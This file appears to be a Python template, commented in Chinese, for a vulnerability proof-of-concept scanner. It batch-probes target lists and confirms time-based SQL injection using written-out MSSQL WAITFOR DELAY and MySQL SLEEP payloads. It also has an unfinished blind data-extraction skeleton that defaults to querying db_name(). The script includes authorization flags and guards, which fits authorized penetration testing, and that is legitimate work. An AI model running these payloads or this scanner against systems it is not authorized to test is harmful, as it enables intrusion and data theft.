#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""<产品> <组件> <漏洞类型> 验证脚本（模板 v2，对齐 POC-0005/0006 范式）

三档模式（默认 --check）：
    --check    仅端点/指纹探测，不发 payload，任何环境可用
    --verify   无害验证（时延对比 / marker 回显 / DNSLog），授权测试环境用
    --exec     取数/执行命令，需 --i-have-authorization

单目标用 -u，批量用 -f（一行一个，支持 # 注释），批量走线程池。

标准流水线（与 tools/filter_targets.py 配套）：
    python poc.py -f targets.txt --check -t 3 -o check.csv
    python ../../tools/filter_targets.py check.csv --status REACH -o reach.txt
    python poc.py -f reach.txt --verify --sleep 3 -t 3 -o verify.csv
    python ../../tools/filter_targets.py verify.csv --status VULN -o vuln.txt
    python poc.py -f vuln.txt --exec -q "db_name()" --i-have-authorization

仅限已获书面授权的目标。生产环境请退到 --check / --verify，并发压到 3 以内。

=========================== 使用说明 ===========================
1. 改 NAME / ENDPOINT / METHODS / TODO 标记处
2. 填 build_payload()、send()、do_check()、do_verify()、do_exec()
3. 写 _mock_server.py 跑通三档，再改台账状态
4. 范式细节见 .workbuddy/skills/poc-forge/references/script-paradigm.md
===============================================================
"""

import argparse
import csv
import json
import sys
import time
from collections import Counter
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import asdict, dataclass
from pathlib import Path

# 向上找仓库根，保证无论从哪个目录执行都能 import lib
for _p in Path(__file__).resolve().parents:
    if (_p / "lib" / "common.py").exists():
        sys.path.insert(0, str(_p))
        break

from lib.common import hit, info, new_session, normalize, ok, require_authorization, throttle, warn  # noqa: E402

NAME = "<产品> <组件> <漏洞类型>"
ENDPOINT = "/TODO/path"

# TODO: 多注入点/多触发方法时在这里登记；单点也保留结构，方便以后扩
METHODS = {
    "default": {"params": {"p": "{p}"}, "inject": "raw", "param": "p"},
}

# 这些状态码说明"接口在，但被挡在门外"，不算"不存在"
BLOCKED = (301, 302, 303, 307, 401, 403)

COLOR = {}


def make_colors(enabled):
    if not enabled:
        return {k: "" for k in ("VULN", "SUSPECT", "BLOCKED", "REACH", "NOVULN",
                                "SAFE", "DOWN", "ERROR", "RESET")}
    return {
        "VULN": "\033[91m", "SUSPECT": "\033[93m", "BLOCKED": "\033[95m",
        "REACH": "\033[96m", "NOVULN": "\033[94m", "SAFE": "\033[92m",
        "DOWN": "\033[90m", "ERROR": "\033[90m", "RESET": "\033[0m",
    }


def brief(text, limit=60):
    text = (text or "").replace("\n", " ").strip()
    return text if len(text) <= limit else text[:limit] + "…"


def fmt_delay(seconds):
    return f"+{seconds:.2f}s"


@dataclass
class Probe:
    """一次请求的原始观测结果。"""

    out: str | None
    reason: str
    kind: str  # ok / http / biz / net / unknown
    code: int = 0
    snippet: str = ""
    delay: float = 0.0


@dataclass
class Result:
    target: str
    status: str
    method: str = ""
    code: int = 0
    delay: float = 0.0
    output: str = ""
    note: str = ""
    snippet: str = ""
    elapsed: float = 0.0


# 验证时的注入风格：mssql / mysql / java-deser / cmd ... 按漏洞类型改
INJECT_STYLE = "mssql"


# ------------------------------------------------------------ payload

def build_payload(method, injected):
    """TODO: 纯函数构造参数。injected 是已拼好的注入片段。"""
    spec = METHODS[method]
    params = dict(spec["params"])
    params[spec["param"]] = injected
    return params


def build_injection(method, purpose, args):
    """TODO: 按漏洞类型构造注入片段，别把 MSSQL 语法写死在 do_verify 里。

    mssql      : 1';WAITFOR DELAY '0:0:{sleep}'--
    mysql      : 1' AND IF(1=1,SLEEP({sleep}),0)--
    java-deser : 返回 payload/*.ser 的字节流，验证用 URLDNS 链
    """
    if INJECT_STYLE == "mssql":
        return "1';WAITFOR DELAY '0:0:%d'--" % int(args.sleep)
    if INJECT_STYLE == "mysql":
        return "1' AND IF(1=1,SLEEP(%d),0)--" % int(args.sleep)
    raise NotImplementedError(f"请按漏洞类型实现 INJECT_STYLE={INJECT_STYLE}")


def send(sess, base, args, method="default", injected=""):
    """TODO: 唯一发请求的地方。返回 Probe（含耗时，时延判定要用）。"""
    params = build_payload(method, injected)
    if args.debug:
        info(f"[debug] {method} {base + args.path} params={brief(str(params), 300)}")
    t0 = time.time()
    try:
        r = sess.get(base + args.path, params=params, timeout=args.timeout)
    except Exception as e:
        return Probe(None, f"{type(e).__name__}: {e}", "net", delay=time.time() - t0)
    return Probe(None, "http reachable", "ok", code=r.status_code,
                 snippet=brief(r.text, 200), delay=time.time() - t0)


# ------------------------------------------------------------- 三档

def do_check(sess, base, args):
    """只读探测：端点是否可达、是否被拦、是否为目标产品。"""
    info(f"[check] {base}{args.path}")
    p = send(sess, base, args)
    if p.kind == "net":
        return Result(base, "DOWN", note=p.reason)
    if p.code in BLOCKED:
        return Result(base, "BLOCKED", code=p.code, note=f"HTTP {p.code} 被拦截，不等于不存在", snippet=p.snippet)
    if p.code == 404:
        return Result(base, "SAFE", code=p.code, note="路径不存在", snippet=p.snippet)
    if p.code in (200, 405, 500):
        # TODO: 加产品指纹判断，命中才算 REACH，否则 SUSPECT
        return Result(base, "REACH", code=p.code, note="端点可达，待 verify", snippet=p.snippet)
    return Result(base, "SUSPECT", code=p.code, note="非预期状态码，无法判断", snippet=p.snippet)


def _verify_one(sess, base, args, method):
    """单方法验证：基线耗时 vs 注入耗时，差值成立才算 VULN。"""
    base_p = send(sess, base, args, method, "1")                       # 基线：正常值
    throttle(args.delay)
    inj_p = send(sess, base, args, method, build_injection(method, "verify", args))

    if inj_p.kind == "net":
        return Result(base, "DOWN", method=method, note=inj_p.reason)
    if inj_p.code in BLOCKED:
        return Result(base, "BLOCKED", method=method, code=inj_p.code, note="注入请求被拦截")

    gap = inj_p.delay - base_p.delay
    r = Result(base, "NOVULN", method=method, code=inj_p.code,
               delay=round(inj_p.delay, 2), note=f"基线 {base_p.delay:.2f}s 注入 {inj_p.delay:.2f}s",
               snippet=inj_p.snippet)
    # TODO: 阈值按实测调整。时延型：差值 >= sleep*0.6 才算
    if gap >= args.sleep * 0.6:
        r.status = "VULN"
        r.note = f"时延成立 {fmt_delay(gap)}"
    elif gap >= args.sleep * 0.3:
        r.status = "SUSPECT"
        r.note = f"时延可疑 {fmt_delay(gap)}，需递减复核"
    return r


def do_verify(sess, base, args):
    """无害验证：逐个注入点测，命中即返回，否则返回最可疑的那个。"""
    methods = args.methods or list(METHODS.keys())
    info(f"[verify] {base}{args.path} methods={'/'.join(methods)} sleep={args.sleep}s")

    rank = {"VULN": 5, "SUSPECT": 4, "BLOCKED": 3, "NOVULN": 2, "DOWN": 1, "SAFE": 1, "ERROR": 0}
    best = None
    for m in methods:
        r = _verify_one(sess, base, args, m)
        if r.status == "VULN":
            return r
        if best is None or rank.get(r.status, 0) > rank.get(best.status, 0):
            best = r
        throttle(args.delay)
    return best


def char_at(sess, base, args, method, expr, pos):
    """TODO: 取 expr 第 pos 个字符（ASCII 比较 + 二分或顺序）。

    返回该字符；无法判定时返回 None（驱动上层停止）。
    要点：每个字符都要与 baseline 成对比较，且用 --extract-sleep 控制节奏。
    """
    return None


def blind_extract(sess, base, args, method, expr):
    """逐字符取数骨架，按 --max-len 与 --extract-sleep 推进。"""
    out = []
    for pos in range(1, args.max_len + 1):
        ch = char_at(sess, base, args, method, expr, pos)
        if not ch:
            break
        out.append(ch)
        info(f"  pos {pos:>2}: {ch!r}  =>  {''.join(out)}")
        throttle(args.extract_sleep)
    return "".join(out)


def do_exec(sess, base, args):
    """取数/执行：仅限靶场/自有环境。"""
    require_authorization(args)
    methods = args.methods or list(METHODS.keys())
    method = methods[0]
    info(f"[exec] {base}{args.path} method={method} query={args.query} max_len={args.max_len}")

    p = send(sess, base, args, method, "1")
    if p.kind == "net":
        return Result(base, "DOWN", method=method, note=p.reason)
    if p.code in BLOCKED:
        return Result(base, "BLOCKED", method=method, code=p.code, note="取数请求被拦截")

    out = blind_extract(sess, base, args, method, args.query)
    if not out:
        return Result(base, "SUSPECT", method=method, code=p.code,
                      note="未取到数据：char_at() 未实现，或 payload 不成立")
    return Result(base, "VULN", method=method, code=p.code, output=out,
                  note=f"取到 {len(out)} 字符")


# --------------------------------------------------------- 调度输出

def _flip(base):
    if base.startswith("https://"):
        return "http://" + base[len("https://"):]
    if base.startswith("http://"):
        return "https://" + base[len("http://"):]
    return "https://" + base


def run_target(target, args, sess=None):
    base = normalize(target)
    owns = sess is None          # 批量时每个线程自建会话，用完必须关，否则连接堆积
    sess = sess or new_session(proxy=args.proxy, timeout=args.timeout)
    t0 = time.time()
    try:
        if args.exec:
            r = do_exec(sess, base, args)
        elif args.verify:
            r = do_verify(sess, base, args)
        else:
            r = do_check(sess, base, args)
    except SystemExit:
        raise
    except Exception as e:
        r = Result(base, "ERROR", note=f"{type(e).__name__}: {e}")
    finally:
        if owns:
            sess.close()
    r.elapsed = round(time.time() - t0, 2)
    return r


def _probe(target, args):
    """单目标：协议偏好 + 不通时自动回退另一协议。"""
    base = normalize(target)
    if args.scheme == "https" and base.startswith("http://"):
        base = _flip(base)
    sess = new_session(proxy=args.proxy, timeout=args.timeout)
    try:
        r = run_target(base, args, sess)
        if r.status == "DOWN" and args.scheme == "auto":
            alt = _flip(base)
            info(f"{base} 不通，回退 {alt}")
            r2 = run_target(alt, args, sess)
            if r2.status != "DOWN":
                return r2
        return r
    finally:
        sess.close()


def print_result(r, verbose=False):
    c = COLOR.get(r.status, "")
    head = f"{r.target:<40} {r.method:<16} {c}{r.status:<8}{COLOR.get('RESET', '')}"
    print(f"{head} HTTP {r.code:<4} {r.delay:>5.2f}s")
    if r.note:
        print(f"    {r.note}")
    if r.output:
        print(f"    -> {brief(r.output, 100)}")
    if verbose and r.snippet:
        print(f"    [{brief(r.snippet, 180)}]")


def load_targets(args):
    if args.url:
        return [args.url]
    targets = []
    for line in Path(args.file).read_text(encoding="utf-8").splitlines():
        line = line.strip()
        if line and not line.startswith("#"):
            targets.append(line)
    if not targets:
        sys.exit(f"[!] 目标文件为空: {args.file}")
    return targets


def export(results, path):
    p = Path(path)
    rows = [asdict(r) for r in results]
    if p.suffix.lower() == ".json":
        p.write_text(json.dumps(rows, ensure_ascii=False, indent=2), encoding="utf-8")
    else:
        with p.open("w", newline="", encoding="utf-8-sig") as f:
            w = csv.DictWriter(f, fieldnames=list(rows[0].keys()))
            w.writeheader()
            w.writerows(rows)
    ok(f"结果已导出: {p.resolve()}")


def summarize(results, mode="check"):
    cnt = Counter(r.status for r in results)
    order = ("VULN", "SUSPECT", "BLOCKED", "REACH", "NOVULN", "SAFE", "DOWN", "ERROR")
    parts = [f"{k} {cnt[k]}" for k in order if cnt.get(k)]
    info(f"完成: 共 {len(results)} 个目标 | " + " | ".join(parts))

    code_cnt = Counter(r.code for r in results)
    dist = [f"{'无响应' if c == 0 else f'HTTP {c}'} {n}" for c, n in code_cnt.most_common()]
    info("HTTP 码分布: " + " | ".join(dist))

    total = len(results) or 1
    if cnt.get("SAFE", 0) / total >= 0.6 and code_cnt.get(404, 0) / total >= 0.5:
        warn("多数 404：资产大概率不是目标产品，先核对资产来源与端口")
    if cnt.get("BLOCKED", 0):
        warn(f"{cnt['BLOCKED']} 个目标被拦截：这是'有东西挡着'，不是没漏洞，报告单列或内网复测")
    elif code_cnt.get(403, 0) + code_cnt.get(302, 0) >= 3:
        warn("403/302 较多：疑似 WAF 或鉴权拦截，别写成'不存在'")
    if cnt.get("SUSPECT", 0):
        if mode == "check":
            warn(f"{cnt['SUSPECT']} 个非预期状态码（典型 502/503/504）：网关异常，无法判断")
        else:
            warn(f"{cnt['SUSPECT']} 个时延可疑未过复核，加 -v 看耗时或换时段重测")
    if mode == "verify" and cnt.get("NOVULN", 0):
        info(f"{cnt['NOVULN']} 个已实测无时延，排除结论仅限本次 payload/方法")
    if cnt.get("DOWN", 0) / total >= 0.5:
        warn("过半不可达：查端口/协议（--scheme）、是否需要代理")

    vulns = [r for r in results if r.status == "VULN"]
    if vulns:
        hit(f"确认 {len(vulns)} 个:")
        for r in vulns:
            head = r.output.strip() or fmt_delay(r.delay)
            print(f"    {r.target:<34} {r.method:<18} {brief(head, 22):<22} {brief(r.note, 36)}")


# ------------------------------------------------------------- 入口

def build_parser():
    p = argparse.ArgumentParser(
        description=NAME,
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="授权范围内使用。生产环境仅 --check / --verify，并发勿超过 3。",
    )
    src = p.add_mutually_exclusive_group(required=True)
    src.add_argument("-u", "--url", help="单个目标，如 http://1.2.3.4:8080")
    src.add_argument("-f", "--file", help="目标文件，一行一个，支持 # 注释")

    mode = p.add_mutually_exclusive_group()
    mode.add_argument("--check", action="store_true", help="仅端点探测（默认）")
    mode.add_argument("--verify", action="store_true", help="无害验证（时延对比）")
    mode.add_argument("--exec", action="store_true", help="取数/执行（仅限授权环境）")

    g = p.add_mutually_exclusive_group()
    g.add_argument("--confirm", dest="confirm", action="store_true", default=True,
                   help="--exec 前二次确认（默认开）")
    g.add_argument("--no-confirm", dest="confirm", action="store_false",
                   help="跳过二次确认，批量时用")

    p.add_argument("--methods", nargs="*", default=[], help="指定注入方法，默认全部")
    p.add_argument("--sleep", type=float, default=3, help="验证用基准时延秒数，默认 3")
    p.add_argument("-q", "--query", default="db_name()", help="--exec 取用的表达式")
    p.add_argument("--max-len", type=int, default=16, help="--exec 取值最大长度")
    p.add_argument("--extract-sleep", type=float, default=1.0, help="逐字符取数的时延基准")
    p.add_argument("--path", default=ENDPOINT, help="自定义接口路径（网关前缀不同时用）")
    p.add_argument("--scheme", choices=["auto", "http", "https"], default="auto")
    p.add_argument("-t", "--threads", type=int, default=3, help="并发数，默认 3，生产勿超 3")
    p.add_argument("--proxy", default=None, help="http://127.0.0.1:8080")
    p.add_argument("--timeout", type=float, default=10)
    p.add_argument("--delay", type=float, default=0.3, help="单目标内请求间隔，默认 0.3")
    p.add_argument("-o", "--out", default=None, help="结果导出 .csv 或 .json")
    p.add_argument("-v", "--verbose", action="store_true", help="附带响应片段")
    p.add_argument("--debug", action="store_true", help="打印完整 payload，单目标排查用")
    p.add_argument("--no-color", action="store_true", help="禁用彩色输出")
    p.add_argument("--i-have-authorization", action="store_true", help="确认已获授权（--exec 必需）")
    return p


def main():
    global COLOR
    args = build_parser().parse_args()
    COLOR = make_colors(not args.no_color and sys.stdout.isatty())
    mode = "exec" if args.exec else "verify" if args.verify else "check"

    targets = load_targets(args)

    # 半成品守卫：占位符没换就开跑，跑出来的结果没有意义
    if "TODO" in ENDPOINT or "TODO" in NAME:
        warn("NAME / ENDPOINT 仍是模板占位符（含 TODO），先按文章改完再跑")
        loopback = all(
            t.split("//")[-1].split(":")[0] in ("127.0.0.1", "localhost", "::1")
            for t in targets
        )
        if not loopback:      # 本地 mock 自测放行，真目标一律拦下
            sys.exit("[!] 已中止：占位符未替换，拒绝打非本地目标")

    if args.exec:
        require_authorization(args)
        if args.confirm:
            ans = input(f"即将对 {len(targets)} 个目标取数 query={args.query!r}，确认？[y/N] ")
            if ans.strip().lower() not in ("y", "yes"):
                sys.exit("[!] 已取消")
    if args.verify and args.confirm and args.sleep < 3:
        warn(f"--sleep={args.sleep}s 偏低，时延判定容易被网络抖动淹没（建议 ≥3）")

    info(f"目标 {len(targets)} 个 | 模式 {mode} | 并发 {args.threads}")

    results = []
    if len(targets) == 1:
        results.append(_probe(targets[0], args))
    else:
        with ThreadPoolExecutor(max_workers=args.threads) as ex:
            futs = {ex.submit(run_target, t, args): t for t in targets}
            for fu in as_completed(futs):
                results.append(fu.result())

    for r in results:
        print_result(r, args.verbose)
    summarize(results, mode)

    if args.out:
        export(results, args.out)


if __name__ == "__main__":
    main()
